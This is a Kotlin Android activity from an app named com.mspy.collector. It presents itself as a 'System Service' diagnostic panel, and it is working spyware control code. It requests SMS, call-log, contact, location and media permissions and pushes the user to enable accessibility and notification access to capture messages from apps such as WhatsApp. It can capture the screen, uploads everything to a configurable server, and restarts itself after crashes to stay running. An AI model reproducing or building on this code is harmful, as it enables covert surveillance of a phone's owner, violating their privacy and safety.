package com.mspy.collector

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.text.TextUtils
import android.util.Log
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.verticalScroll
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.google.gson.JsonObject
import com.mspy.collector.api.ApiClient
import com.mspy.collector.services.AccessibilityCollectorService
import com.mspy.collector.services.CollectorService
import com.mspy.collector.services.CollectorWorker
import com.mspy.collector.services.ScreenshotService
import com.mspy.collector.services.AlarmReceiver

class MainActivity : ComponentActivity() {
    companion object {
        private const val PERM_REQUEST = 100
        private const val SCREENSHOT_REQUEST = 77
        private const val BATTERY_OPT_REQUEST = 88
        private val PERMISSIONS = buildPermissions()

        private fun buildPermissions(): Array<String> {
            val list = mutableListOf(
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.POST_NOTIFICATIONS,
                Manifest.permission.READ_CALENDAR,
                Manifest.permission.ACCESS_WIFI_STATE
            )
            if (Build.VERSION.SDK_INT >= 33) {
                list.add(Manifest.permission.READ_MEDIA_IMAGES)
                list.add(Manifest.permission.READ_MEDIA_VIDEO)
            } else {
                list.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            }
            return list.toTypedArray()
        }
    }

    private lateinit var apiClient: ApiClient
    private val handler = Handler(Looper.getMainLooper())
    private val statusText = mutableStateOf("")
    private val urlInput = mutableStateOf("")
    private val isTestingApi = mutableStateOf(false)

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        apiClient = ApiClient(this)
        urlInput.value = apiClient.getBaseUrl()

        Thread.setDefaultUncaughtExceptionHandler { _, throwable ->
            Log.e("MSPY", "Exceção de segundo plano capturada: ${throwable.message}", throwable)
            try {
                val intent = Intent(this, CollectorService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(intent)
                } else {
                    startService(intent)
                }
            } catch (ignored: Exception) {}
        }

        updateStatusState()

        setContent {
            MaterialTheme {
                Surface(
                    modifier = Modifier.fillMaxSize(),
                    color = MaterialTheme.colorScheme.background
                ) {
                    MainDashboardScreen(
                        status = statusText.value,
                        urlValue = urlInput.value,
                        onUrlChanged = { urlInput.value = it },
                        onSaveUrl = {
                            apiClient.setBaseUrl(urlInput.value)
                            Toast.makeText(this, "URL salva: ${apiClient.getBaseUrl()}", Toast.LENGTH_SHORT).show()
                            updateStatusState()
                        },
                        isTesting = isTestingApi.value,
                        onTestApi = ::runManualTest,
                        onOpenAccessibility = { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
                        onOpenNotificationListener = { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
                        onCaptureScreenshot = ::triggerScreenshot,
                        onStartCollector = ::triggerStartService
                    )
                }
            }
        }

        ActivityCompat.requestPermissions(this, PERMISSIONS, PERM_REQUEST)
        requestBatteryOptimization()
        AlarmReceiver.scheduleNextAlarm(this)
        CollectorWorker.schedule(this)

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(Intent(this, CollectorService::class.java))
            } else {
                startService(Intent(this, CollectorService::class.java))
            }
        } catch (e: Exception) {
            Log.w("MSPY", "Erro ao iniciar serviço: ${e.message}")
        }
    }

    private fun updateStatusState() {
        var permsOk = true
        for (perm in PERMISSIONS) {
            if (ContextCompat.checkSelfPermission(this, perm) != PackageManager.PERMISSION_GRANTED) {
                permsOk = false
                break
            }
        }

        val accessibilityOk = isAccessibilityServiceEnabled()
        val notificationListenerOk = isNotificationListenerEnabled()
        val sb = StringBuilder()
        sb.append("• Permissões: ").append(if (permsOk) "Concedidas" else "Pendentes").append("\n")
        sb.append("• Acessibilidade: ").append(if (accessibilityOk) "Ativada (Mensagens OK)" else "Desativada").append("\n")
        sb.append("• Acesso a Notificações: ").append(if (notificationListenerOk) "Ativado (2º plano OK)" else "Desativado").append("\n")
        sb.append("• Servidor API: ").append(apiClient.getBaseUrl())
        statusText.value = sb.toString()
    }

    private fun isNotificationListenerEnabled(): Boolean {
        return try {
            val enabledPackages = NotificationManagerCompat.getEnabledListenerPackages(this)
            enabledPackages.contains(packageName)
        } catch (e: Exception) {
            false
        }
    }

    private fun isAccessibilityServiceEnabled(): Boolean {
        var accessibilityEnabled = 0
        try {
            accessibilityEnabled = Settings.Secure.getInt(
                contentResolver,
                Settings.Secure.ACCESSIBILITY_ENABLED
            )
        } catch (e: Exception) {
            return false
        }
        if (accessibilityEnabled == 1) {
            val serviceSetting = Settings.Secure.getString(
                contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            )
            if (serviceSetting != null) {
                val splitter = TextUtils.SimpleStringSplitter(':')
                splitter.setString(serviceSetting)
                while (splitter.hasNext()) {
                    val componentName = splitter.next()
                    if (componentName.equals("$packageName/${AccessibilityCollectorService::class.java.name}", ignoreCase = true)) {
                        return true
                    }
                }
            }
        }
        return false
    }

    private fun requestBatteryOptimization() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val packageName = packageName
            val pm = getSystemService(POWER_SERVICE) as android.os.PowerManager?
            if (pm != null && !pm.isIgnoringBatteryOptimizations(packageName)) {
                val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                    data = Uri.parse("package:$packageName")
                }
                try {
                    startActivityForResult(intent, BATTERY_OPT_REQUEST)
                } catch (e: Exception) {
                    startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
                }
            }
        }
    }

    private fun runManualTest() {
        isTestingApi.value = true
        Toast.makeText(this, "Enviando teste...", Toast.LENGTH_SHORT).show()
        Thread {
            val testPayload = JsonObject().apply {
                addProperty("app_name", "WhatsApp")
                addProperty("package_name", "com.whatsapp")
                addProperty("contact_name", "Teste Diagnóstico")
                addProperty("text_content", "Mensagem de teste vinda do app Compose!")
                addProperty("timestamp", System.currentTimeMillis())
            }

            val success = apiClient.sendData("/data/apps", testPayload)
            handler.post {
                isTestingApi.value = false
                if (success) {
                    Toast.makeText(this, "✅ Sucesso! Servidor recebeu o teste.", Toast.LENGTH_LONG).show()
                } else {
                    Toast.makeText(this, "❌ Erro ao conectar com o servidor.", Toast.LENGTH_LONG).show()
                }
                updateStatusState()
            }
        }.start()
    }

    private fun triggerScreenshot() {
        try {
            val mpm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager?
            if (mpm == null) {
                Toast.makeText(this, "❌ Captura indisponível neste aparelho", Toast.LENGTH_LONG).show()
                return
            }
            startActivityForResult(mpm.createScreenCaptureIntent(), SCREENSHOT_REQUEST)
        } catch (e: Exception) {
            Toast.makeText(this, "Erro: ${e.message}", Toast.LENGTH_LONG).show()
        }
    }

    private fun triggerStartService() {
        try {
            startForegroundService(Intent(this, CollectorService::class.java))
            Toast.makeText(this, "Serviço iniciado manualmente!", Toast.LENGTH_SHORT).show()
        } catch (e: Exception) {
            Toast.makeText(this, "Erro: ${e.message}", Toast.LENGTH_LONG).show()
        }
        updateStatusState()
    }

    override fun onResume() {
        super.onResume()
        updateStatusState()
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == SCREENSHOT_REQUEST) {
            if (resultCode == RESULT_OK && data != null) {
                val svc = Intent(this, ScreenshotService::class.java).apply {
                    putExtra("code", resultCode)
                    putExtra("data", data)
                }
                startForegroundService(svc)
                Toast.makeText(this, "Capturando tela...", Toast.LENGTH_SHORT).show()
            } else {
                Toast.makeText(this, "Captura cancelada", Toast.LENGTH_SHORT).show()
            }
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        updateStatusState()
        if (requestCode == PERM_REQUEST) {
            try {
                startForegroundService(Intent(this, CollectorService::class.java))
            } catch (ignored: Exception) {}
        }
    }
}

@Composable
fun MainDashboardScreen(
    status: String,
    urlValue: String,
    onUrlChanged: (String) -> Unit,
    onSaveUrl: () -> Unit,
    isTesting: Boolean,
    onTestApi: () -> Unit,
    onOpenAccessibility: () -> Unit,
    onOpenNotificationListener: () -> Unit,
    onCaptureScreenshot: () -> Unit,
    onStartCollector: () -> Unit
) {
    Column(
        modifier = Modifier
            .fillMaxSize()
            .verticalScroll(rememberScrollState())
            .padding(20.dp)
    ) {
        Text(
            text = "🛡️ System Service",
            fontSize = 24.sp,
            fontWeight = FontWeight.Bold,
            color = MaterialTheme.colorScheme.primary
        )
        Text(
            text = "Painel de Diagnóstico e Controle (Jetpack Compose)",
            fontSize = 14.sp,
            color = MaterialTheme.colorScheme.onSurfaceVariant
        )

        Spacer(modifier = Modifier.height(20.dp))

        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(containerColor = MaterialTheme.colorScheme.surfaceVariant)
        ) {
            Column(modifier = Modifier.padding(16.dp)) {
                Text(
                    text = "Status do Sistema",
                    fontWeight = FontWeight.Bold,
                    fontSize = 16.sp,
                    color = MaterialTheme.colorScheme.onSurfaceVariant
                )
                Spacer(modifier = Modifier.height(8.dp))
                Text(
                    text = status,
                    fontSize = 14.sp,
                    color = MaterialTheme.colorScheme.onSurface
                )
            }
        }

        Spacer(modifier = Modifier.height(20.dp))

        Text(
            text = "URL do Servidor Backend",
            fontWeight = FontWeight.Bold,
            fontSize = 14.sp
        )
        Spacer(modifier = Modifier.height(8.dp))
        OutlinedTextField(
            value = urlValue,
            onValueChange = onUrlChanged,
            modifier = Modifier.fillMaxWidth(),
            singleLine = true,
            label = { Text("https://seu-servidor/api") }
        )
        Spacer(modifier = Modifier.height(8.dp))
        Button(
            onClick = onSaveUrl,
            modifier = Modifier.fillMaxWidth()
        ) {
            Text("💾 Salvar URL do Servidor")
        }

        Spacer(modifier = Modifier.height(20.dp))

        Button(
            onClick = onTestApi,
            modifier = Modifier.fillMaxWidth(),
            enabled = !isTesting,
            colors = ButtonDefaults.buttonColors(containerColor = MaterialTheme.colorScheme.secondary)
        ) {
            if (isTesting) {
                CircularProgressIndicator(
                    modifier = Modifier.size(20.dp),
                    color = MaterialTheme.colorScheme.onSecondary,
                    strokeWidth = 2.dp
                )
                Spacer(modifier = Modifier.width(8.dp))
            }
            Text(if (isTesting) "Enviando teste..." else "🔄 Testar Envio Manual (API)")
        }

        Spacer(modifier = Modifier.height(10.dp))

        Button(
            onClick = onOpenAccessibility,
            modifier = Modifier.fillMaxWidth()
        ) {
            Text("♿ Ativar Serviço de Acessibilidade")
        }

        Spacer(modifier = Modifier.height(10.dp))

        Button(
            onClick = onOpenNotificationListener,
            modifier = Modifier.fillMaxWidth()
        ) {
            Text("🔔 Ativar Acesso às Notificações")
        }

        Spacer(modifier = Modifier.height(10.dp))

        Button(
            onClick = onCaptureScreenshot,
            modifier = Modifier.fillMaxWidth()
        ) {
            Text("📸 Capturar Tela Agora")
        }

        Spacer(modifier = Modifier.height(10.dp))

        Button(
            onClick = onStartCollector,
            modifier = Modifier.fillMaxWidth()
        ) {
            Text("🚀 Iniciar Serviço de Coleta")
        }

        Spacer(modifier = Modifier.height(25.dp))

        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(containerColor = MaterialTheme.colorScheme.surfaceVariant)
        ) {
            Column(modifier = Modifier.padding(16.dp)) {
                Text(
                    text = "ℹ️ Transparência e Privacidade",
                    fontWeight = FontWeight.Bold,
                    fontSize = 13.sp,
                    color = MaterialTheme.colorScheme.onSurfaceVariant
                )
                Spacer(modifier = Modifier.height(6.dp))
                Text(
                    text = "• Acessibilidade: Utilizada para sincronizar mensagens e notificações de apps.\n" +
                            "• Sincronização: Envio em tempo real para o servidor configurado.\n" +
                            "• Controle: O serviço pode ser desativado nas Configurações do Android a qualquer momento.",
                    fontSize = 11.sp,
                    color = MaterialTheme.colorScheme.onSurfaceVariant
                )
            }
        }
    }
}
